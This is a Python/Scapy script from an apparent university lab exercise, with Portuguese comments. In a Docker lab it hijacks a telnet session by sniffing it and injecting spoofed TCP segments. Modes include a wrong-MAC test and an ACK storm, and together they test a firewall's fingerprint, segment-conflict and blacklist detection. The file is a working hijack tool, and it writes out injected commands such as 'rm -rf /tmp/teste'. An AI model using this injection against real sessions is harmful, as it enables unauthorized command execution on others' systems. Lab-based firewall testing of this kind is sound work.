#!/usr/bin/env python3
"""TCP Session Hijacking (TP2 Task 3): injeta tráfego na sessão telnet do cliente.

Corre no container do atacante (10.9.0.105). A br-ext está em modo hub, por isso a eth0
do atacante vê também o tráfego entre o cliente (10.9.0.5) e a firewall: dá para
observar o MAC, o TTL, o IP ID e o par seq/ack da sessão sem estar no meio dela.

    docker exec -it atacante python3 /opt/ataques/hijacking.py [comando] [modo]

Sem `modo` (ou com o comando por omissão "touch /tmp/pwned"), injeta um único pacote de
dados que finge ser do cliente: mesmo IP, mesmo MAC de origem, mesmo TTL, e um IP ID
próximo do visto — isto é o que deixa passar a Linha A (impressão digital). O seq usado
é o seq onde o cliente ia continuar a escrever; como o cliente não sabe da injeção,
continua a usar esse mesmo seq no próximo carácter que escrever, por isso os dois
segmentos chegam à firewall com o mesmo seq e conteúdo diferente — ativa a Linha B
(conflito de segmentos) e a terminação da sessão (RST aos dois lados).

Para testar a Linha C (blacklist), usa um comando da blacklist como primeiro argumento:
    docker exec -it atacante python3 /opt/ataques/hijacking.py "rm -rf /tmp/teste"

Modos (segundo argumento):
  errado      Testa a Linha A: usa o MAC real do atacante em vez do MAC do cliente.
              A firewall deve descartar o pacote e bloquear temporariamente esse MAC,
              sem terminar a sessão.
                  docker exec -it atacante python3 /opt/ataques/hijacking.py "touch /tmp/pwned" errado

  ack_storm   Testa a Linha B (variante ACK storm): em vez de um pacote de dados,
              dispara uma rajada de ACKs idênticos (mesmo seq/ack, sem dados) fingindo
              ser o cliente. Não precisa de MAC/TTL/IP ID corretos, porque o detetor de
              ACK storm corre antes de qualquer verificação de impressão digital.
                  docker exec -it atacante python3 /opt/ataques/hijacking.py "" ack_storm [n_pacotes]

Nota: cada corrida sniffa UM pacote novo da sessão viva. Correr o script várias vezes
seguidas sem o cliente escrever nada entretanto reutiliza o mesmo pacote capturado.
"""
import sys
import time

from scapy.all import IP, TCP, Ether, Raw, get_if_hwaddr, sendp, sniff

SERVIDOR = "192.168.60.5"
PORTA_TELNET = 23
IFACE = "eth0"

comando = sys.argv[1] if len(sys.argv) > 1 else "touch /tmp/pwned\r\n"
modo = sys.argv[2] if len(sys.argv) > 2 else ""
n_pacotes = int(sys.argv[3]) if len(sys.argv) > 3 else 40

if not comando.endswith(("\r\n", "\n")):
    comando += "\r\n"
payload = comando.encode()

print("[hijack] à escuta na eth0; escreve algo no telnet do cliente para eu ver a sessão...",
      flush=True)


def observar(pkt):
    """Guarda os dados do último segmento enviado pelo cliente para o telnet do servidor."""
    if not (pkt.haslayer(TCP) and pkt[IP].dst == SERVIDOR and pkt[TCP].dport == PORTA_TELNET):
        return None
    if not pkt.haslayer(Raw):
        return None   # só interessa um segmento com dados, para ter seq/ack coerentes
    tcp = pkt[TCP]
    return {
        "mac": pkt[Ether].src,
        "mac_fw": pkt[Ether].dst,
        "ip": pkt[IP].src,
        "porta": tcp.sport,
        "ttl": pkt[IP].ttl,
        "ip_id": pkt[IP].id,
        "seq": tcp.seq,
        "ack": tcp.ack,
        "prox_seq": tcp.seq + len(bytes(pkt[Raw].load)),
    }


capturados = sniff(
    iface=IFACE, filter=f"tcp port {PORTA_TELNET}", store=True, count=1,
    lfilter=lambda pkt: observar(pkt) is not None,
)
sessao = observar(capturados[0])

print(f"[hijack] sessão vista: {sessao['ip']}:{sessao['porta']} -> "
      f"{SERVIDOR}:{PORTA_TELNET} (mac={sessao['mac']}, ttl={sessao['ttl']}, "
      f"ip_id={sessao['ip_id']})", flush=True)

if modo == "ack_storm":
    # Linha B, ACK storm: uma rajada de ACKs idênticos (sem dados), fingindo ser o
    # cliente. Não precisa de MAC/TTL corretos: o detetor de ACK storm corre antes
    # de qualquer verificação de impressão digital, e só olha para pacotes sem dados.
    pacote = (
        Ether(src=sessao["mac"], dst=sessao["mac_fw"]) /
        IP(src=sessao["ip"], dst=SERVIDOR, ttl=sessao["ttl"]) /
        TCP(sport=sessao["porta"], dport=PORTA_TELNET, flags="A",
            seq=sessao["seq"], ack=sessao["ack"])
    )
    print(f"[hijack] a testar a Linha B (ACK storm): {n_pacotes} ACKs idênticos "
          f"(seq={sessao['seq']}, ack={sessao['ack']})...", flush=True)
    inicio = time.monotonic()
    # count= numa só chamada: muito mais rápido que um ciclo Python (reutiliza o
    # socket), para caber tudo dentro de ACK_STORM_DUR (1 s por omissão).
    sendp(pacote, iface=IFACE, count=n_pacotes, inter=0, verbose=False)
    duracao = time.monotonic() - inicio
    print(f"[hijack] enviados em {duracao:.3f} s. Se demorou mais de 1 s, repete com "
          "um número menor de pacotes.", flush=True)

else:
    mac_errado = modo == "errado"
    mac_origem = get_if_hwaddr(IFACE) if mac_errado else sessao["mac"]

    if mac_errado:
        print(f"[hijack] a testar a Linha A: usando o MAC do atacante ({mac_origem}) "
              "em vez do MAC do cliente.", flush=True)

    pacote = (
        Ether(src=mac_origem, dst=sessao["mac_fw"]) /
        IP(src=sessao["ip"], dst=SERVIDOR, ttl=sessao["ttl"], id=sessao["ip_id"] + 1) /
        TCP(sport=sessao["porta"], dport=PORTA_TELNET, flags="PA",
            seq=sessao["prox_seq"], ack=sessao["ack"]) /
        Raw(load=payload)
    )

    print(f"[hijack] a injetar {payload!r} com seq={sessao['prox_seq']}...", flush=True)
    sendp(pacote, iface=IFACE, verbose=False)

    if mac_errado:
        print("[hijack] enviado. A sessão deve continuar viva: escreve algo no telnet do "
              "cliente para confirmar.", flush=True)
    else:
        print("[hijack] enviado. Escreve mais uma linha no telnet do cliente para completar "
              "o conflito de segmentos (o cliente vai repetir o mesmo seq).", flush=True)